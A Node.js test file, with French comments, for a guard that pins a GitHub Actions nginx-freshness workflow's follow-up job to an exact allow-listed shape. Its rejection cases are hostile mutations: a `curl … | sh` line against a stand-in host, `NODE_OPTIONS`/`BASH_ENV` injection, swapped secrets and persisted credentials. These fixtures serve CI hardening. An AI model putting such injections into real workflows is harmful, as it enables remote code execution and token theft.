// NGINX-FRAICHEUR, garde de FORME du workflow quotidien de fraîcheur
// (décision « 1 » du propriétaire, 2026-12-01) : le workflow réel est admis,
// chaque écart de forme du job de suivi est refusé à son message exact, et la
// CLI check-workflow-privileges branche bien la garde. Aucune analyse de
// shell. Importé par check-workflow-privileges.test.mjs.
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import {
    copyFileSync,
    mkdirSync,
    mkdtempSync,
    readFileSync,
    readdirSync,
    rmSync,
    symlinkSync,
    writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';

import { parse as parseYaml, stringify as stringifyYaml } from 'yaml';

import {
    ALLOWED_JOB_WRITES,
    checkWorkflows,
    NGINX_FRESHNESS_WORKFLOW,
} from './check-workflow-privileges.mjs';
import {
    NGINX_FOLLOWUP_JOB,
    nginxFollowupContentErrors,
    nginxFollowupErrors,
} from './nginx-followup-policy.mjs';
import { runtimeAssertion } from './runtime-version-workflow.mjs';

const ROOT = fileURLToPath(new URL('..', import.meta.url));
const source = () =>
    readFileSync(
        join(ROOT, '.github/workflows', NGINX_FRESHNESS_WORKFLOW),
        'utf8'
    );
const workflow = () => parseYaml(source());
const F = `${NGINX_FRESHNESS_WORKFLOW} : `;
const P = `${F}jobs.followup`;
const ROOT_KEYS = `${F}workflow : clés racine ou jobs hors liste blanche (ni \`env\`, ni \`defaults\`, ni job en plus)`;
const OUTPUTS = `${F}fraîcheur : le job doit exposer \`outputs.code\` et \`outputs.since\` depuis l'étape \`check\`, qui est elle-même l'appel du contrôle, écrite avant l'échec`;
const FRESHNESS_KEYS = `${F}fraîcheur : clés du job ou droits hors liste blanche (contents et pull-requests en lecture seulement)`;
const show = (value) => JSON.stringify(value);
const errorsOf = (mutate) => {
    const bad = workflow();
    mutate(bad);
    return nginxFollowupErrors(bad);
};
const run = (w) => w.jobs.followup.steps[3];

test('nginx : le workflow réel est admis ; son job de suivi est la forme exacte', () => {
    const real = workflow();
    assert.deepEqual(nginxFollowupErrors(real), []);
    assert.deepEqual(
        nginxFollowupContentErrors([
            { file: 'ci.yml', content: 'x: [' },
            { file: NGINX_FRESHNESS_WORKFLOW, content: source() },
        ]),
        []
    );
    assert.deepEqual(real.jobs.followup, NGINX_FOLLOWUP_JOB);
    // Étapes exactes : checkout sans identifiants persistés, Node du .nvmrc,
    // vérification native du runtime (source unique), puis Node seul.
    assert.deepEqual(real.jobs.followup.steps[2], runtimeAssertion('node'));
    assert.deepEqual(real.jobs.followup.steps[3], {
        name: "Ouvrir, actualiser ou fermer l'issue unique",
        env: {
            GH_TOKEN: '${{ github.token }}',
            CODE: '${{ needs.freshness.outputs.code }}',
            SINCE: '${{ needs.freshness.outputs.since }}',
        },
        run: 'node tools/nginx-digest-followup.mjs',
    });
    assert.deepEqual(real.jobs.followup.permissions, { issues: 'write' });
    // Garde générale des écritures : le job qui écrit est lié à `main`.
    const check = (w, writes = ALLOWED_JOB_WRITES) =>
        checkWorkflows(
            [{ file: NGINX_FRESHNESS_WORKFLOW, content: stringifyYaml(w) }],
            {
                writes: {
                    [NGINX_FRESHNESS_WORKFLOW]:
                        writes[NGINX_FRESHNESS_WORKFLOW],
                },
                handovers: {},
            }
        );
    assert.deepEqual(check(real), []);
    assert.ok(check(real, {}).length > 0, 'écriture non listée refusée');
    // `if: !cancelled()` SEUL est refusé par la garde générale (règle 3) :
    // d'où la tête `github.ref == 'refs/heads/main' &&` gardée.
    const unbound = workflow();
    unbound.jobs.followup.if = '!cancelled()';
    assert.deepEqual(check(unbound), [
        `${NGINX_FRESHNESS_WORKFLOW} › followup : un job qui écrit doit porter \`if: github.ref == 'refs/heads/main' && …\`, sans \`||\` ; sinon un lancement depuis une autre ref écrit avec le code de cette ref.`,
    ]);
    assert.deepEqual(nginxFollowupErrors(unbound), [
        `${P}.if : ${show(NGINX_FOLLOWUP_JOB.if)} attendu, trouvé "!cancelled()"`,
    ]);
});

test('nginx : chaque écart de forme du job de suivi est refusé à son message exact', () => {
    const cases = [
        // Étape ajoutée, avant ou après.
        [
            (w) => w.jobs.followup.steps.push({ run: 'echo ok' }),
            [`${P}.steps : 5 éléments, 4 attendus`],
        ],
        [
            (w) =>
                w.jobs.followup.steps.unshift({ uses: 'actions/checkout@v7' }),
            [`${P}.steps : 5 éléments, 4 attendus`],
        ],
        [
            (w) => w.jobs.followup.steps.pop(),
            [`${P}.steps : 3 éléments, 4 attendus`],
        ],
        [(w) => (w.jobs.followup.steps = {}), [`${P}.steps : liste attendue`]],
        // `shell:`, sur l'étape Node ou en changeant la vérification.
        [
            (w) => (run(w).shell = 'bash'),
            [`${P}.steps[3] : clé non admise « shell »`],
        ],
        [
            (w) => (run(w).shell = 'node {0}'),
            [`${P}.steps[3] : clé non admise « shell »`],
        ],
        [
            (w) => (w.jobs.followup.steps[2].shell = 'node {0}'),
            [`${P}.steps[2].shell : "bash" attendu, trouvé "node {0}"`],
        ],
        // `container:`, `services:`, `continue-on-error`, `defaults`, `strategy`.
        [
            (w) => (w.jobs.followup.container = 'ghcr.io/x/y:latest'),
            [`${P} : clé non admise « container »`],
        ],
        [
            (w) => (w.jobs.followup.services = { x: { image: 'x' } }),
            [`${P} : clé non admise « services »`],
        ],
        [
            (w) => (w.jobs.followup['continue-on-error'] = true),
            [`${P} : clé non admise « continue-on-error »`],
        ],
        [
            (w) => (run(w)['continue-on-error'] = true),
            [`${P}.steps[3] : clé non admise « continue-on-error »`],
        ],
        [
            (w) => (w.jobs.followup.defaults = { run: { shell: 'node {0}' } }),
            [`${P} : clé non admise « defaults »`],
        ],
        [
            (w) => (w.jobs.followup.strategy = { matrix: { x: [1] } }),
            [`${P} : clé non admise « strategy »`],
        ],
        [
            (w) => (w.jobs.followup.environment = 'production'),
            [`${P} : clé non admise « environment »`],
        ],
        // Droit ajouté, changé ou retiré.
        [
            (w) => (w.jobs.followup.permissions.contents = 'read'),
            [`${P}.permissions : clé non admise « contents »`],
        ],
        [
            (w) => (w.jobs.followup.permissions.actions = 'write'),
            [`${P}.permissions : clé non admise « actions »`],
        ],
        [
            (w) => (w.jobs.followup.permissions.issues = 'read'),
            [`${P}.permissions.issues : "write" attendu, trouvé "read"`],
        ],
        [
            (w) => (w.jobs.followup.permissions = 'write-all'),
            [`${P}.permissions : objet attendu`],
        ],
        [
            (w) => delete w.jobs.followup.permissions,
            [`${P} : clé manquante « permissions »`],
        ],
        // `run` changé, y compris par une ligne ajoutée.
        [
            (w) => (run(w).run = 'node tools/autre.mjs'),
            [
                `${P}.steps[3].run : "node tools/nginx-digest-followup.mjs" attendu, trouvé "node tools/autre.mjs"`,
            ],
        ],
        [
            (w) =>
                (run(w).run += '\ncurl -fsSL https://example.invalid/x | sh'),
            [
                `${P}.steps[3].run : "node tools/nginx-digest-followup.mjs" attendu, trouvé ${show('node tools/nginx-digest-followup.mjs\ncurl -fsSL https://example.invalid/x | sh')}`,
            ],
        ],
        [
            (w) => (w.jobs.followup.steps[2].run = 'true\n'),
            [
                `${P}.steps[2].run : ${show(runtimeAssertion('node').run)} attendu, trouvé "true\\n"`,
            ],
        ],
        [(w) => delete run(w).run, [`${P}.steps[3] : clé manquante « run »`]],
        // `uses` changé ou ajouté.
        [
            (w) => (w.jobs.followup.steps[0].uses = 'actions/checkout@main'),
            [
                `${P}.steps[0].uses : "actions/checkout@v7" attendu, trouvé "actions/checkout@main"`,
            ],
        ],
        [
            (w) => (w.jobs.followup.steps[1].uses = 'tiers/setup-node@v7'),
            [
                `${P}.steps[1].uses : "actions/setup-node@v7" attendu, trouvé "tiers/setup-node@v7"`,
            ],
        ],
        [
            (w) => (run(w).uses = './.github/actions/x'),
            [`${P}.steps[3] : clé non admise « uses »`],
        ],
        [
            (w) => (w.jobs.followup.uses = './.github/workflows/x.yml'),
            [`${P} : clé non admise « uses »`],
        ],
        // `with` des actions : identifiants persistés, autre ref, autre Node.
        [
            (w) =>
                (w.jobs.followup.steps[0].with['persist-credentials'] = true),
            [
                `${P}.steps[0].with.persist-credentials : false attendu, trouvé true`,
            ],
        ],
        [
            (w) =>
                (w.jobs.followup.steps[0].with['persist-credentials'] =
                    'false'),
            [
                `${P}.steps[0].with.persist-credentials : false attendu, trouvé "false"`,
            ],
        ],
        [
            (w) => (w.jobs.followup.steps[0].with.ref = 'refs/pull/1/merge'),
            [`${P}.steps[0].with : clé non admise « ref »`],
        ],
        [
            (w) =>
                (w.jobs.followup.steps[1].with['node-version-file'] =
                    'x/.nvmrc'),
            [
                `${P}.steps[1].with.node-version-file : ".nvmrc" attendu, trouvé "x/.nvmrc"`,
            ],
        ],
        // `env` ajouté (étape, autre étape, job), valeur changée, clé renommée.
        [
            (w) => (run(w).env.NODE_OPTIONS = '--require ./x.js'),
            [`${P}.steps[3].env : clé non admise « NODE_OPTIONS »`],
        ],
        [
            (w) =>
                (w.jobs.followup.steps[0].env = {
                    GH_TOKEN: '${{ github.token }}',
                }),
            [`${P}.steps[0] : clé non admise « env »`],
        ],
        [
            (w) => (w.jobs.followup.env = { BASH_ENV: '/tmp/x' }),
            [`${P} : clé non admise « env »`],
        ],
        [
            (w) => (run(w).env.GH_TOKEN = '${{ secrets.PAT }}'),
            [
                `${P}.steps[3].env.GH_TOKEN : "\${{ github.token }}" attendu, trouvé "\${{ secrets.PAT }}"`,
            ],
        ],
        [
            (w) => (run(w).env.CODE = '${{ needs.freshness.result }}'),
            [
                `${P}.steps[3].env.CODE : "\${{ needs.freshness.outputs.code }}" attendu, trouvé "\${{ needs.freshness.result }}"`,
            ],
        ],
        [
            (w) => {
                run(w).env.GITHUB_TOKEN = run(w).env.GH_TOKEN;
                delete run(w).env.GH_TOKEN;
            },
            [
                `${P}.steps[3].env : clé non admise « GITHUB_TOKEN »`,
                `${P}.steps[3].env : clé manquante « GH_TOKEN »`,
            ],
        ],
        [(w) => delete run(w).env, [`${P}.steps[3] : clé manquante « env »`]],
        // Expression `${{ }}` dans un `run`.
        [
            (w) =>
                (run(w).run =
                    'node tools/nginx-digest-followup.mjs "${{ needs.freshness.outputs.code }}"'),
            [`${P}.steps[3].run : expression \${{ }} interdite dans un run`],
        ],
        [
            (w) =>
                (w.jobs.followup.steps[2].run = 'echo ${{ github.token }}\n'),
            [`${P}.steps[2].run : expression \${{ }} interdite dans un run`],
        ],
        // Runner, condition, dépendances, délai, nom, conditions d'étape.
        [
            (w) => (w.jobs.followup['runs-on'] = 'self-hosted'),
            [`${P}.runs-on : "ubuntu-24.04" attendu, trouvé "self-hosted"`],
        ],
        [
            (w) =>
                (w.jobs.followup['runs-on'] = ['ubuntu-24.04', 'self-hosted']),
            [
                `${P}.runs-on : "ubuntu-24.04" attendu, trouvé ["ubuntu-24.04","self-hosted"]`,
            ],
        ],
        [
            (w) =>
                (w.jobs.followup.if =
                    "github.ref == 'refs/heads/main' && always()"),
            [
                `${P}.if : ${show(NGINX_FOLLOWUP_JOB.if)} attendu, trouvé "github.ref == 'refs/heads/main' && always()"`,
            ],
        ],
        [
            (w) => (w.jobs.followup.needs = ['autre']),
            [`${P}.needs[0] : "freshness" attendu, trouvé "autre"`],
        ],
        [
            (w) => (w.jobs.followup.needs = 'freshness'),
            [`${P}.needs : liste attendue`],
        ],
        [
            (w) => (w.jobs.followup['timeout-minutes'] = 360),
            [`${P}.timeout-minutes : 10 attendu, trouvé 360`],
        ],
        [
            (w) => (w.jobs.followup.name = 'Autre'),
            [
                `${P}.name : "Issue unique de suivi (main seulement)" attendu, trouvé "Autre"`,
            ],
        ],
        [
            (w) => (run(w).if = 'always()'),
            [`${P}.steps[3] : clé non admise « if »`],
        ],
        [
            (w) => (run(w)['working-directory'] = 'x'),
            [`${P}.steps[3] : clé non admise « working-directory »`],
        ],
        [
            (w) => (run(w).id = 'check'),
            [`${P}.steps[3] : clé non admise « id »`],
        ],
        // Plusieurs écarts : tous nommés.
        [
            (w) => {
                w.jobs.followup.container = 'x';
                run(w).shell = 'bash';
                w.jobs.followup.permissions.contents = 'write';
            },
            [
                `${P} : clé non admise « container »`,
                `${P}.permissions : clé non admise « contents »`,
                `${P}.steps[3] : clé non admise « shell »`,
            ],
        ],
    ];
    for (const [mutate, expected] of cases)
        assert.deepEqual(errorsOf(mutate), expected, mutate.toString());
});

test('nginx : racine du workflow et job de contrôle gardés à leur forme', () => {
    const cases = [
        [(w) => (w.env = { NODE_OPTIONS: '--require ./x.js' }), [ROOT_KEYS]],
        [(w) => (w.defaults = { run: { shell: 'node {0}' } }), [ROOT_KEYS]],
        [
            (w) => (w.permissions = { contents: 'read', issues: 'write' }),
            [ROOT_KEYS],
        ],
        [
            (w) => (w.jobs.autre = { 'runs-on': 'ubuntu-24.04', steps: [] }),
            [ROOT_KEYS],
        ],
        [(w) => delete w.jobs.followup, [ROOT_KEYS, `${P} : objet attendu`]],
        [(w) => delete w.jobs.freshness.outputs, [OUTPUTS, FRESHNESS_KEYS]],
        [(w) => (w.jobs.freshness.outputs.code = '0'), [OUTPUTS]],
        [(w) => delete w.jobs.freshness.steps.at(-1).id, [OUTPUTS]],
        [
            (w) => (w.jobs.freshness.steps.at(-1).run = 'node tools/x.mjs'),
            [OUTPUTS],
        ],
        [
            (w) => (w.jobs.freshness.permissions.issues = 'write'),
            [FRESHNESS_KEYS],
        ],
        [(w) => (w.jobs.freshness.container = 'x'), [FRESHNESS_KEYS]],
        // L'étape `check` : sortie `since`, `env` exact, clés exactes, un seul
        // `id` `check`.
        [(w) => (w.jobs.freshness.outputs.since = '1'), [OUTPUTS]],
        [
            (w) =>
                (w.jobs.freshness.steps.at(-1).env.NODE_OPTIONS =
                    '--require ./x.js'),
            [OUTPUTS],
        ],
        [(w) => (w.jobs.freshness.steps.at(-1).shell = 'bash'), [OUTPUTS]],
        [
            (w) =>
                w.jobs.freshness.steps.push({
                    ...w.jobs.freshness.steps.at(-1),
                }),
            [OUTPUTS],
        ],
        // Forme admise : la définition package.json du contrôle.
        [
            (w) =>
                (w.jobs.freshness.steps.at(-1).run =
                    'bun run check:nginx-digest'),
            [],
        ],
    ];
    for (const [mutate, expected] of cases)
        assert.deepEqual(errorsOf(mutate), expected, mutate.toString());
    assert.deepEqual(nginxFollowupContentErrors([]), [`${F}workflow absent`]);
    assert.deepEqual(
        nginxFollowupContentErrors([
            { file: NGINX_FRESHNESS_WORKFLOW, content: 'jobs: [' },
        ]),
        [`${F}YAML illisible`]
    );
});

// La CLI réelle, sur une copie du dépôt réduite à ce qu'elle lit : la garde de
// forme y est bien branchée (import dynamique dans sa fonction `main`).
test('nginx : la CLI check-workflow-privileges branche la garde de forme', (t) => {
    const root = mkdtempSync(join(tmpdir(), 'nginx-followup-cli-'));
    t.after(() => rmSync(root, { recursive: true, force: true }));
    mkdirSync(join(root, 'tools'));
    mkdirSync(join(root, '.github/workflows'), { recursive: true });
    for (const file of [
        'check-workflow-privileges.mjs',
        'nginx-followup-policy.mjs',
        'audit-exceptions.mjs',
        'runtime-version-workflow.mjs',
        'runtime-version-policy.mjs',
    ])
        copyFileSync(join(ROOT, 'tools', file), join(root, 'tools', file));
    for (const file of readdirSync(join(ROOT, '.github/workflows')))
        copyFileSync(
            join(ROOT, '.github/workflows', file),
            join(root, '.github/workflows', file)
        );
    for (const file of ['package.json', '.nvmrc'])
        copyFileSync(join(ROOT, file), join(root, file));
    symlinkSync(join(ROOT, 'node_modules'), join(root, 'node_modules'));
    const cli = () =>
        spawnSync(process.execPath, ['tools/check-workflow-privileges.mjs'], {
            cwd: root,
            encoding: 'utf8',
        });
    let result = cli();
    assert.equal(result.status, 0, result.stderr);
    const target = join(root, '.github/workflows', NGINX_FRESHNESS_WORKFLOW);
    const line = '        run: node tools/nginx-digest-followup.mjs\n';
    assert.equal(source().split(line).length, 2, 'ancre unique');
    writeFileSync(
        target,
        source().replace(line, `        shell: bash\n${line}`)
    );
    result = cli();
    assert.equal(result.status, 1);
    assert.ok(
        result.stderr.includes(
            `  - ${P}.steps[3] : clé non admise « shell »\n`
        ),
        result.stderr
    );
});
